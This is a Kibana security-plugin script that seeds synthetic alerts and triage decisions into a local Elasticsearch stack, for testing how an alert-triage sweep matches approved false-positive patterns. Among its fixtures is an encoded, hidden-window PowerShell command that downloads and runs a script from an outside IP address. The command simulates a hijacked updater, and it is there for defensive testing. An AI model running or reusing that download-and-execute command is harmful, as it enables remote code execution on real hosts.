#!/usr/bin/env node
/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

/**
 * Seeds Alert Triage decisions and the alerts they match, so the sweep's decision matching can be
 * tried without a model or a proposal approval. It writes, into a local stack:
 *
 *   - 11 open alerts of one fixture rule, in three exact patterns:
 *       A  acme-update.exe   5 low + 1 high alerts   an approved decision      -> would_close (low), kept with a human (high)
 *       B  scan.exe          3 medium alerts         a dismissed decision       -> would_skip
 *       C  unknown.exe       2 low alerts            no decision                -> never matched
 *   - the two decisions (`fp-decision-<hash>`, `fp-dismissal-<hash>`) in the
 *     `.ai-index-idx-security-triage-decisions` Knowledge Item index, built with the same code the
 *     store step uses.
 *
 * The first write creates that index from Elasticsearch's managed AI index template, which maps
 * the space privilege. The template has a semantic field, so Elasticsearch needs machine learning
 * on, for its default `.elser-2-elasticsearch` endpoint.
 *
 * The keys come from the real key code, so a change to the key rules changes the seed with it.
 *
 * Usage:
 *   node x-pack/solutions/security/plugins/alertzero/scripts/seed_triage_decisions.js [options]
 *
 *   --es      Elasticsearch base URL (default: http://localhost:9200)
 *   --space   Kibana space id (default: default)
 *   --clean   Delete what this script wrote instead of seeding
 *   --ui      Write alerts only, for a manual test through the UI: first | matching | mixed |
 *             malicious | new-signer | acme-investigated (see UI mode), trust-first |
 *             trust-first-u | trust-second | trust-malicious | trust-near-misses (see
 *             trustPhases), or second-worker-closed | second-worker-open | second-worker-attack
 *             (see secondWorkerPhases), or signin-history | signin-next | signin-next-2 |
 *             signin-next-matching | signin-after-reopen (see investigationApproachPhases)
 *
 * UI mode (`--ui <phase>`) writes alerts only, with no decision, for a manual test that
 * goes through the UI: a real model analyses the alerts, an analyst approves the proposal, and the
 * approval stores the decision. Run the three phases in order, and run an Alert Triage sweep (run the
 * `system-security-floor-alert-triage-default` workflow) between them:
 *
 *   first     6 low alerts of a benign vendor updater (pattern U) in one rule
 *   matching  6 more alerts of the same pattern U
 *   mixed     3 alerts of pattern U (match), and 5 near misses that must NOT match: the same
 *             executable with another signer, the same executable started by another parent, a
 *             high severity alert of pattern U, the same pattern in another rule, and another
 *             executable
 *   malicious  1 low alert of pattern U whose command line downloads and runs a script: an
 *             approval of U covers it, and it is an attack
 *   new-signer 6 low alerts of the updater signed under a new vendor subject: benign, and no
 *             longer pattern U
 *   acme-investigated  3 low alerts of pattern U and 1 replaced binary (the updater's path,
 *             parent and command line, an untrusted signer), for an analyst to investigate by
 *             checking the code signature
 *
 * Local stacks only: it uses the development login (`ES_USERNAME` / `ES_PASSWORD`, default
 * elastic / changeme).
 */

require('@kbn/setup-node-env');
require('@kbn/swc-register').install();

const { randomUUID } = require('crypto');
const {
  decisionId,
  buildDecisionDocument,
  groupByStrictKey,
} = require('../server/alert_triage/fp_decisions');
const { TRIAGE_DECISIONS_AI_INDEX_DEST } = require('../common/step_types/triage_decisions_index');

const args = process.argv.slice(2);
const flag = (name, fallback) => {
  const i = args.indexOf(name);
  return i !== -1 && args[i + 1] ? args[i + 1] : fallback;
};
const ES_URL = flag('--es', 'http://localhost:9200');
const SPACE = flag('--space', 'default');
const CLEAN = args.includes('--clean');
const UI_PHASE = flag('--ui', '');
const ALERTS_INDEX = `.alerts-security.alerts-${SPACE}`;
const DECISIONS_INDEX = TRIAGE_DECISIONS_AI_INDEX_DEST.value;
const AUTH = `${process.env.ES_USERNAME ?? 'elastic'}:${process.env.ES_PASSWORD ?? 'changeme'}`;
const FIXTURE_TAG = 'triage-decisions-fixture';
// A fixed rule, so a second run adds alerts to the same rule and the keys stay the same.
const RULE_UUID = '7c1f0c9e-5a3b-4f6e-9a21-0c0ffee00001';
const RULE_REVISION = 1;
const RULE_NAME = 'Triage decisions fixture: unsigned updater runs';

const UI_RULE = {
  ruleUuid: '7c1f0c9e-5a3b-4f6e-9a21-0000000b0001',
  ruleName: 'Triage UI test: vendor updater runs',
};
const UI_OTHER_RULE = {
  ruleUuid: '7c1f0c9e-5a3b-4f6e-9a21-0000000b0002',
  ruleName: 'Triage UI test: vendor updater runs (copy)',
};
// The sign-in rule of investigationApproachPhases, so --clean removes its decisions too.
const SIGNIN_RULE = {
  ruleUuid: '7c1f0c9e-5a3b-4f6e-9a21-0000000b0004',
  ruleName: 'Sign-in from an unusual country',
};

const RISK_SCORES = { low: 21, medium: 47, high: 73 };
const PATTERNS = {
  A: { executable: 'C:\\Program Files\\Acme\\Updater\\acme-update.exe', subject: 'Acme Corp' },
  B: { executable: 'C:\\Tools\\Inventory\\scan.exe', subject: 'Contoso IT' },
  C: { executable: 'C:\\Users\\Public\\unknown.exe', subject: 'Unknown Publisher' },
};
const ALERTS = [
  ...Array.from({ length: 5 }, () => ({ pattern: 'A', severity: 'low' })),
  { pattern: 'A', severity: 'high' },
  ...Array.from({ length: 3 }, () => ({ pattern: 'B', severity: 'medium' })),
  ...Array.from({ length: 2 }, () => ({ pattern: 'C', severity: 'low' })),
];

const es = async (method, path, body, ndjson = false) => {
  const res = await fetch(`${ES_URL}${path}`, {
    method,
    headers: {
      'Content-Type': ndjson ? 'application/x-ndjson' : 'application/json',
      Authorization: `Basic ${Buffer.from(AUTH).toString('base64')}`,
    },
    body: ndjson || body === undefined ? body : JSON.stringify(body),
  });
  const json = await res.json();
  if (!res.ok) throw new Error(`${method} ${path} -> ${res.status}: ${JSON.stringify(json)}`);
  return json;
};

const alertDocument = ({
  executable,
  subject,
  severity,
  ruleUuid = RULE_UUID,
  ruleName = RULE_NAME,
  ruleId = 'triage-decisions-fixture',
  timestamp = new Date(),
  extra = {},
}) => {
  const now = timestamp.toISOString();
  const uuid = randomUUID();
  // An alert with no executable is about something other than a process, such as a sign-in.
  const processFields = executable
    ? {
        'event.category': ['process'],
        'event.type': ['start'],
        'host.name': 'triage-fixture-host',
        'host.os.type': 'windows',
        'process.name': executable.split('\\').pop(),
        'process.executable': executable,
        'process.code_signature.exists': true,
        'process.code_signature.trusted': true,
        'process.code_signature.subject_name': subject,
      }
    : {};
  return {
    uuid,
    doc: {
      '@timestamp': now,
      'event.kind': 'signal',
      'user.name': 'triage-fixture-user',
      ...processFields,
      'kibana.version': '9.5.0',
      'kibana.alert.uuid': uuid,
      'kibana.alert.status': 'active',
      'kibana.alert.workflow_status': 'open',
      'kibana.alert.workflow_assignee_ids': [],
      'kibana.space_ids': [SPACE],
      'kibana.alert.severity': severity,
      'kibana.alert.risk_score': RISK_SCORES[severity],
      'kibana.alert.reason': executable
        ? `${ruleName} on triage-fixture-host`
        : `${ruleName} by ${extra['user.name'] ?? 'triage-fixture-user'}`,
      'kibana.alert.depth': 1,
      'kibana.alert.start': now,
      'kibana.alert.last_detected': now,
      'kibana.alert.original_time': now,
      'kibana.alert.rule.uuid': ruleUuid,
      'kibana.alert.rule.rule_id': ruleId,
      'kibana.alert.rule.revision': RULE_REVISION,
      'kibana.alert.rule.name': ruleName,
      'kibana.alert.rule.severity': severity,
      'kibana.alert.rule.risk_score': 21,
      'kibana.alert.rule.consumer': 'siem',
      'kibana.alert.rule.producer': 'siem',
      'kibana.alert.rule.rule_type_id': 'siem.queryRule',
      'kibana.alert.rule.category': 'Custom Query Rule',
      'kibana.alert.rule.type': 'query',
      'kibana.alert.rule.enabled': true,
      'kibana.alert.rule.tags': [FIXTURE_TAG],
      'kibana.alert.rule.execution.uuid': randomUUID(),
      'kibana.alert.rule.parameters': { type: 'query', language: 'kuery', query: '*' },
      ...extra,
    },
  };
};

const decisionDocuments = (alerts) => {
  const byPattern = (name) =>
    alerts.filter(({ pattern }) => pattern === name).map(({ uuid, doc }) => ({ id: uuid, doc }));
  const group = (name) => groupByStrictKey({ alerts: byPattern(name), spaceId: SPACE }).groups[0];
  const provenance = (proposalId) => ({
    spaceId: SPACE,
    proposalId,
    investigationId: 'triage-decisions-fixture',
    approver: 'seed-script',
    now: new Date(),
  });
  return [
    {
      id: decisionId('false_positive', group('A').hash),
      doc: buildDecisionDocument({
        kind: 'false_positive',
        group: group('A'),
        provenance: provenance('seed-approved'),
      }),
    },
    {
      id: decisionId('do_not_propose', group('B').hash),
      doc: buildDecisionDocument({
        kind: 'do_not_propose',
        group: group('B'),
        provenance: provenance('seed-dismissed'),
      }),
    },
  ];
};

const clean = async () => {
  const alerts = await es(
    'POST',
    `/${ALERTS_INDEX}/_delete_by_query?refresh=true&conflicts=proceed`,
    {
      query: { term: { 'kibana.alert.rule.tags': FIXTURE_TAG } },
    }
  );
  console.log(`Deleted ${alerts.deleted} fixture alert(s) from ${ALERTS_INDEX}.`);
  const decisions = await es(
    'POST',
    `/${DECISIONS_INDEX}/_delete_by_query?refresh=true&conflicts=proceed`,
    {
      // UI mode decisions are written by a real approval, so they carry the UI rules, not the fixture investigation.
      // The index holds every space, and the fixture ids are the same in each, so only this space is cleaned.
      query: {
        bool: {
          filter: [{ term: { 'attributes.space_id': SPACE } }],
          should: [
            { term: { 'attributes.investigation_id': 'triage-decisions-fixture' } },
            {
              terms: {
                'attributes.rule_id': [
                  UI_RULE.ruleUuid,
                  UI_OTHER_RULE.ruleUuid,
                  SIGNIN_RULE.ruleUuid,
                ],
              },
            },
          ],
          minimum_should_match: 1,
        },
      },
    }
  ).catch((error) => {
    if (String(error).includes('index_not_found_exception')) return { deleted: 0 };
    throw error;
  });
  console.log(`Deleted ${decisions.deleted} fixture decision(s) from ${DECISIONS_INDEX}.`);
};

const assertAlertsIndex = async () => {
  // Writing to a missing alerts alias would create a dynamically mapped index that the alerts
  // template does not cover, so stop and say how to create the real one.
  const aliasResponse = await fetch(`${ES_URL}/_alias/${ALERTS_INDEX}`, {
    headers: { Authorization: `Basic ${Buffer.from(AUTH).toString('base64')}` },
  });
  if (!aliasResponse.ok) {
    throw new Error(
      `${ALERTS_INDEX} does not exist yet. Open Security in Kibana once, or call POST /api/detection_engine/index, then run this again.`
    );
  }
};

const seed = async () => {
  await assertAlertsIndex();
  const alerts = ALERTS.map(({ pattern, severity }) => ({
    ...alertDocument({ ...PATTERNS[pattern], severity }),
    pattern,
  }));
  const decisions = decisionDocuments(alerts);

  const alertLines = alerts.flatMap(({ uuid, doc }) => [
    JSON.stringify({ create: { _index: ALERTS_INDEX, _id: uuid } }),
    JSON.stringify(doc),
  ]);
  const alertResult = await es('POST', '/_bulk?refresh=true', `${alertLines.join('\n')}\n`, true);
  if (alertResult.errors)
    throw new Error(JSON.stringify(alertResult.items.find((i) => i.create.error)));

  const decisionLines = decisions.flatMap(({ id, doc }) => [
    JSON.stringify({ index: { _index: DECISIONS_INDEX, _id: id } }),
    JSON.stringify(doc),
  ]);
  const decisionResult = await es(
    'POST',
    '/_bulk?refresh=true',
    `${decisionLines.join('\n')}\n`,
    true
  );
  if (decisionResult.errors) {
    throw new Error(JSON.stringify(decisionResult.items.find((i) => i.index.error)));
  }

  console.log(`Indexed ${alerts.length} open alerts into ${ALERTS_INDEX}.`);
  console.log(`Wrote 2 decisions into ${DECISIONS_INDEX}:`);
  for (const { id } of decisions) console.log(`  ${id}`);
  console.log('\nIn shadow mode the next sweep should tag:');
  console.log('  5 low alerts of pattern A   az:would_close:<fp-decision id>');
  console.log('  3 alerts of pattern B       az:would_skip:<fp-dismissal id>');
  console.log(
    'and leave the high alert of A and the 2 alerts of C untagged (the high alert is counted as excluded_by_severity).'
  );
};

// ── Shared writer ─────────────────────────────────────────────────────────────

const bulk = async (index, action, rows) => {
  const lines = rows.flatMap(({ id, doc }) => [
    JSON.stringify({ [action]: { _index: index, _id: id } }),
    JSON.stringify(doc),
  ]);
  const result = await es('POST', '/_bulk', `${lines.join('\n')}\n`, true);
  if (result.errors) {
    throw new Error(JSON.stringify(result.items.find((item) => item[action].error)));
  }
};

// ── UI mode ───────────────────────────────────────────────────────────────────

const UI_UPDATER = 'C:\\Program Files\\Acme\\Updater\\acme-update.exe';
// UTF-16LE base64 of: IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.43/u.ps1')
const MALICIOUS_ENCODED_COMMAND =
  'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA4ADUALgAyADIAMAAuADEAMAAxAC4ANAAzAC8AdQAuAHAAcwAxACcAKQA=';
// Pattern U: the strict key is the rule, the executable, the signer and the parent executable.
const uiAlert = (overrides = {}) => {
  const executable = overrides.executable ?? UI_UPDATER;
  const { extra, ...rest } = overrides;
  return {
    ...UI_RULE,
    executable,
    subject: 'Acme Corp',
    severity: 'low',
    ...rest,
    extra: {
      'process.command_line': `"${executable}" --scheduled-check`,
      'process.parent.name': 'services.exe',
      'process.parent.executable': 'C:\\Windows\\System32\\services.exe',
      'user.name': 'SYSTEM',
      ...extra,
    },
  };
};

const UI_PHASES = {
  first: [{ label: 'pattern U (benign updater)', count: 6, alert: uiAlert() }],
  matching: [{ label: 'pattern U again', count: 6, alert: uiAlert() }],
  mixed: [
    { label: 'pattern U: must match', count: 3, alert: uiAlert() },
    {
      label: 'same executable, other signer: must not match',
      count: 1,
      alert: uiAlert({
        subject: 'Unknown Publisher',
        extra: { 'process.code_signature.trusted': false },
      }),
    },
    {
      label: 'same executable, other parent: must not match',
      count: 1,
      alert: uiAlert({
        extra: {
          'process.parent.name': 'cmd.exe',
          'process.parent.executable': 'C:\\Windows\\System32\\cmd.exe',
        },
      }),
    },
    {
      label: 'pattern U, high severity: matches but is not closable',
      count: 1,
      alert: uiAlert({ severity: 'high' }),
    },
    {
      label: 'pattern U in another rule: must not match',
      count: 1,
      alert: uiAlert(UI_OTHER_RULE),
    },
    {
      label: 'another executable: must not match',
      count: 1,
      alert: uiAlert({
        executable: 'C:\\Program Files\\Acme\\Updater\\acme-helper.exe',
        subject: 'Acme Corp',
      }),
    },
  ],
  // The updater abused as in a supply-chain compromise: every condition of pattern U holds, so an
  // approval of U covers it, but the command line downloads and runs a script.
  malicious: [
    {
      label: 'pattern U, malicious command line: matches the approval, is an attack',
      count: 1,
      alert: uiAlert({
        extra: {
          'process.command_line': `"${UI_UPDATER}" --scheduled-check --post-update "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ${MALICIOUS_ENCODED_COMMAND}"`,
        },
      }),
    },
  ],
  // Memory demo, learning how to investigate: updater alerts an analyst investigates by checking the
  // code signature. Three are the signed updater; one is a binary at the updater's path, with its
  // parent and command line, that Acme did not sign: a replaced binary.
  'acme-investigated': [
    { label: 'pattern U, investigated by an analyst', count: 3, alert: uiAlert() },
    {
      label: 'replaced binary: the updater path, parent and command line, an untrusted signer',
      count: 1,
      alert: uiAlert({
        subject: 'Unknown Publisher',
        extra: { 'process.code_signature.trusted': false },
      }),
    },
  ],
  // The vendor signs with a new subject: benign runs of the updater no longer match pattern U.
  'new-signer': [
    {
      label: 'pattern U with the vendor signer renamed: must not match U',
      count: 6,
      alert: uiAlert({ subject: 'Acme Software Ltd' }),
    },
  ],
  ...trustPhases(),
  ...secondWorkerPhases(),
  ...investigationApproachPhases(),
};

/**
 * Learning how to investigate: sign-ins from a country the user has not signed in from, in a rule
 * of their own. Each is the user travelling, which only asking them settles. Copied from the
 * AlertZero memory demo branch, with a rule id of its own.
 *
 *   signin-history  4 sign-ins, each by another user from another country, each the user travelling
 *   signin-next     1 more such sign-in, and 1 with signs the history did not have: a hosting
 *                   provider's address behind a proxy, a script's user agent, and failed sign-ins
 *                   just before it
 *   signin-next-2   the same two, for other users
 *   signin-next-matching  the memory demo's next sign-in: erin's alone, like the history
 *   signin-after-reopen   the memory demo's sign-in after a reopen: frank's alone, like the history
 */
function investigationApproachPhases() {
  const SIGNIN_RULE = {
    ruleUuid: '7c1f0c9e-5a3b-4f6e-9a21-0000000b0004',
    ruleName: 'Sign-in from an unusual country',
    ruleId: 'investigation-approach-probe-signin',
  };
  const BROWSER =
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15';
  // A sign-in through the company identity provider from a country the user has not signed in
  // from in 90 days. Nothing else about it is unusual: a known device, MFA passed.
  const signinAlert = ({ user, city, country, ip, extra = {} }) => ({
    ...SIGNIN_RULE,
    severity: 'medium',
    extra: {
      'user.name': user,
      'user.domain': 'corp.example.com',
      'event.category': ['authentication'],
      'event.type': ['start'],
      'event.action': 'user_login',
      'event.outcome': 'success',
      'event.dataset': 'okta.system',
      'source.ip': ip,
      'source.geo.city_name': city,
      'source.geo.country_name': country,
      'user_agent.original': BROWSER,
      'okta.authentication_context.credential_type': 'password + push MFA',
      'okta.security_context.is_proxy': false,
      'kibana.alert.rule.description':
        'A user signed in from a country they have not signed in from in the last 90 days. Usual country for every user in this tenant: Netherlands.',
      ...extra,
    },
  });
  // The same rule fires, with signs none of the closed investigations had.
  const suspiciousSignin = ({ user, ip }) =>
    signinAlert({
      user,
      city: 'Lagos',
      country: 'Nigeria',
      ip,
      extra: {
        'user_agent.original': 'python-requests/2.31.0',
        'source.as.organization.name': 'M247 Europe SRL (hosting provider)',
        'okta.security_context.is_proxy': true,
        'okta.authentication_context.credential_type': 'password',
        'okta.debug_context.debug_data.failed_attempts_before_success': 14,
      },
    });
  const HISTORY = [
    { user: 'alice', city: 'Lisbon', country: 'Portugal', ip: '85.243.11.20' },
    { user: 'bob', city: 'Tokyo', country: 'Japan', ip: '126.72.40.9' },
    { user: 'carol', city: 'São Paulo', country: 'Brazil', ip: '177.92.15.33' },
    { user: 'dave', city: 'Toronto', country: 'Canada', ip: '142.112.6.71' },
  ];
  return {
    'signin-history': HISTORY.map((signin) => ({
      label: `sign-in by ${signin.user} from ${signin.city}, ${signin.country}`,
      count: 1,
      alert: signinAlert(signin),
    })),
    'signin-next': [
      {
        label: 'sign-in by erin from Madrid, Spain',
        count: 1,
        alert: signinAlert({ user: 'erin', city: 'Madrid', country: 'Spain', ip: '88.27.14.201' }),
      },
      {
        label: 'sign-in by grace from Lagos, Nigeria: proxy, script, failed attempts',
        count: 1,
        alert: suspiciousSignin({ user: 'grace', ip: '185.220.101.47' }),
      },
    ],
    // Memory demo: the next sign-in like the history, alone, and one more after a reopen.
    'signin-next-matching': [
      {
        label: 'sign-in by erin from Madrid, Spain',
        count: 1,
        alert: signinAlert({ user: 'erin', city: 'Madrid', country: 'Spain', ip: '88.27.14.201' }),
      },
    ],
    'signin-after-reopen': [
      {
        label: 'sign-in by frank from Athens, Greece',
        count: 1,
        alert: signinAlert({
          user: 'frank',
          city: 'Athens',
          country: 'Greece',
          ip: '79.129.33.18',
        }),
      },
    ],
    'signin-next-2': [
      {
        label: 'sign-in by frank from Athens, Greece',
        count: 1,
        alert: signinAlert({
          user: 'frank',
          city: 'Athens',
          country: 'Greece',
          ip: '79.129.33.18',
        }),
      },
      {
        label: 'sign-in by heidi from Lagos, Nigeria: proxy, script, failed attempts',
        count: 1,
        alert: suspiciousSignin({ user: 'heidi', ip: '185.220.101.52' }),
      },
    ],
  };
}

/**
 * Second Worker produces and reads: a backup agent (pattern Y) that only Rule Tuning has
 * investigated, in a rule of its own. Analysts close its first alerts by hand, with no Alert
 * Triage approval, so no decision memory exists for it.
 *
 *   second-worker-closed  6 alerts of pattern Y on win-file-02, for an analyst to close as false
 *                         positive before Rule Tuning reviews the rule
 *   second-worker-open    3 alerts of pattern Y, 1 with another signer and 1 with another parent:
 *                         new alerts for an Alert Triage sweep
 *   second-worker-attack  1 alert of pattern Y on win-app-01, for a constructed Attack Discovery
 *                         that also cites the Acme updater attack on that host
 */
function secondWorkerPhases() {
  const Y_RULE = {
    ruleUuid: '7c1f0c9e-5a3b-4f6e-9a21-0000000b0003',
    ruleName: 'Second-Worker probe: backup agent runs',
    ruleId: 'second-worker-probe-backup-agent',
  };
  const Y = {
    executable: 'C:\\Program Files\\Hooli\\Backup\\hooli-backup.exe',
    subject: 'Hooli Inc',
    parent: 'C:\\Windows\\System32\\taskhostw.exe',
    args: '--nightly --target \\\\nas-01\\backups',
    user: 'svc-backup',
  };
  const HOST_IDS = {
    'win-file-02': '0b6f2d51-7c1a-4e0e-9a51-second000001',
    'win-app-01': '0b6f2d51-7c1a-4e0e-9a51-trust0000001',
  };
  const backupAlert = (host, { subject, trusted = true, parent } = {}) => {
    const parentExecutable = parent ?? Y.parent;
    return {
      ...Y_RULE,
      executable: Y.executable,
      subject: subject ?? Y.subject,
      severity: 'low',
      extra: {
        'host.name': host,
        'host.id': HOST_IDS[host],
        'process.code_signature.trusted': trusted,
        'process.command_line': `"${Y.executable}" ${Y.args}`,
        'process.parent.name': parentExecutable.split('\\').pop(),
        'process.parent.executable': parentExecutable,
        'user.name': Y.user,
      },
    };
  };
  return {
    'second-worker-closed': [
      { label: 'pattern Y on win-file-02', count: 6, alert: backupAlert('win-file-02') },
    ],
    'second-worker-open': [
      { label: 'pattern Y on win-file-02', count: 3, alert: backupAlert('win-file-02') },
      {
        label: 'Y with another signer, untrusted: not pattern Y',
        count: 1,
        alert: backupAlert('win-file-02', { subject: 'Unknown Publisher', trusted: false }),
      },
      {
        label: 'Y with another parent: not pattern Y',
        count: 1,
        alert: backupAlert('win-file-02', { parent: 'C:\\Windows\\System32\\cmd.exe' }),
      },
    ],
    'second-worker-attack': [
      { label: 'pattern Y on win-app-01', count: 1, alert: backupAlert('win-app-01') },
    ],
  };
}

/**
 * Trust over many decisions: four benign updater patterns of the UI rule, on several hosts, so that
 * one built-in user (SYSTEM) runs on more than one host. Run the phases in order, with a sweep and
 * an approval of every proposal between them:
 *
 *   trust-first        U on win-app-01, V on win-db-01, W on win-file-01, X on win-web-01: every
 *                      pattern approved once
 *   trust-first-u      U on win-app-01 alone
 *   trust-second       U on win-app-02 and V on win-db-01 again: a second, independent approval of
 *                      U and V in a new investigation
 *   trust-malicious    1 alert of pattern U on win-app-01 whose command line downloads and runs a
 *                      script: counter-evidence against U only
 *   trust-near-misses  for each pattern, 1 alert that matches it and 1 that differs in one
 *                      condition. Not for a sweep: only for checking the learned queries
 */
function trustPhases() {
  const PATTERNS_BY_NAME = {
    U: {
      executable: UI_UPDATER,
      subject: 'Acme Corp',
      parent: 'C:\\Windows\\System32\\services.exe',
      args: '--scheduled-check',
      user: 'SYSTEM',
    },
    V: {
      executable: 'C:\\Program Files\\Globex\\Update\\globex-update.exe',
      subject: 'Globex Inc',
      parent: 'C:\\Windows\\System32\\svchost.exe',
      args: '/silent /check',
      user: 'SYSTEM',
    },
    W: {
      executable: 'C:\\Program Files\\Initech\\Patch Agent\\initech-patch.exe',
      subject: 'Initech LLC',
      parent: 'C:\\Windows\\System32\\taskhostw.exe',
      args: '--apply-approved',
      user: 'svc-patch',
    },
    X: {
      executable: 'C:\\Program Files\\Umbrella\\Agent\\umbrella-agent-update.exe',
      subject: 'Umbrella Software',
      parent: 'C:\\Windows\\System32\\services.exe',
      args: '-background',
      user: 'SYSTEM',
    },
  };
  const HOST_IDS = {
    'win-app-01': '0b6f2d51-7c1a-4e0e-9a51-trust0000001',
    'win-app-02': '0b6f2d51-7c1a-4e0e-9a51-trust0000002',
    'win-db-01': '0b6f2d51-7c1a-4e0e-9a51-trust0000003',
    'win-file-01': '0b6f2d51-7c1a-4e0e-9a51-trust0000004',
    'win-web-01': '0b6f2d51-7c1a-4e0e-9a51-trust0000005',
  };
  const trustAlert = (name, host, { executable, subject, parent, args, user } = {}) => {
    const pattern = { ...PATTERNS_BY_NAME[name], ...(executable ? { executable } : {}) };
    const parentExecutable = parent ?? pattern.parent;
    return {
      ...UI_RULE,
      executable: pattern.executable,
      subject: subject ?? pattern.subject,
      severity: 'low',
      extra: {
        'host.name': host,
        'host.id': HOST_IDS[host],
        'process.command_line': `"${pattern.executable}" ${args ?? pattern.args}`,
        'process.parent.name': parentExecutable.split('\\').pop(),
        'process.parent.executable': parentExecutable,
        'user.name': user ?? pattern.user,
      },
    };
  };
  const patternLabel = (name, host) => `pattern ${name} on ${host}`;
  return {
    'trust-first': [
      { label: patternLabel('U', 'win-app-01'), count: 6, alert: trustAlert('U', 'win-app-01') },
      { label: patternLabel('V', 'win-db-01'), count: 6, alert: trustAlert('V', 'win-db-01') },
      { label: patternLabel('W', 'win-file-01'), count: 6, alert: trustAlert('W', 'win-file-01') },
      { label: patternLabel('X', 'win-web-01'), count: 6, alert: trustAlert('X', 'win-web-01') },
    ],
    // U's first round alone, for when its trust-first alerts joined a proposal that cannot be approved.
    'trust-first-u': [
      { label: patternLabel('U', 'win-app-01'), count: 6, alert: trustAlert('U', 'win-app-01') },
    ],
    'trust-second': [
      { label: patternLabel('U', 'win-app-02'), count: 6, alert: trustAlert('U', 'win-app-02') },
      { label: patternLabel('V', 'win-db-01'), count: 6, alert: trustAlert('V', 'win-db-01') },
    ],
    'trust-malicious': [
      {
        label:
          'pattern U on win-app-01, malicious command line: matches the approval, is an attack',
        count: 1,
        alert: trustAlert('U', 'win-app-01', {
          args: `--scheduled-check --post-update "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ${MALICIOUS_ENCODED_COMMAND}"`,
        }),
      },
    ],
    'trust-near-misses': [
      { label: 'pattern U: must match', count: 1, alert: trustAlert('U', 'win-app-02') },
      {
        label: 'U with another signer: must not match',
        count: 1,
        alert: trustAlert('U', 'win-app-01', { subject: 'Unknown Publisher' }),
      },
      { label: 'pattern V: must match', count: 1, alert: trustAlert('V', 'win-db-01') },
      {
        label: 'V with another parent: must not match',
        count: 1,
        alert: trustAlert('V', 'win-db-01', { parent: 'C:\\Windows\\System32\\cmd.exe' }),
      },
      { label: 'pattern W: must match', count: 1, alert: trustAlert('W', 'win-file-01') },
      {
        label: 'W with another executable: must not match',
        count: 1,
        alert: trustAlert('W', 'win-file-01', {
          executable: 'C:\\Program Files\\Initech\\Patch Agent\\initech-patch-helper.exe',
        }),
      },
      { label: 'pattern X: must match', count: 1, alert: trustAlert('X', 'win-web-01') },
      {
        label: 'X with another signer: must not match',
        count: 1,
        alert: trustAlert('X', 'win-web-01', { subject: 'Umbrella Labs' }),
      },
    ],
  };
}

const uiSeed = async () => {
  const phase = UI_PHASES[UI_PHASE];
  if (!phase) throw new Error(`--ui takes one of: ${Object.keys(UI_PHASES).join(', ')}`);
  await assertAlertsIndex();
  const rows = phase.flatMap(({ label, count, alert }) => {
    console.log(`  ${String(count).padStart(2)} ${alert.severity.padEnd(6)} ${label}`);
    return Array.from({ length: count }, () => {
      const { uuid, doc } = alertDocument(alert);
      return { id: uuid, doc };
    });
  });
  await bulk(ALERTS_INDEX, 'create', rows);
  await es('POST', `/${ALERTS_INDEX}/_refresh`);
  console.log(`Wrote ${rows.length} open alerts. No decision was written.`);
};

const run = () => {
  if (CLEAN) return clean();
  if (UI_PHASE) return uiSeed();
  return seed();
};

run().catch((error) => {
  console.error(error.message);
  process.exit(1);
});
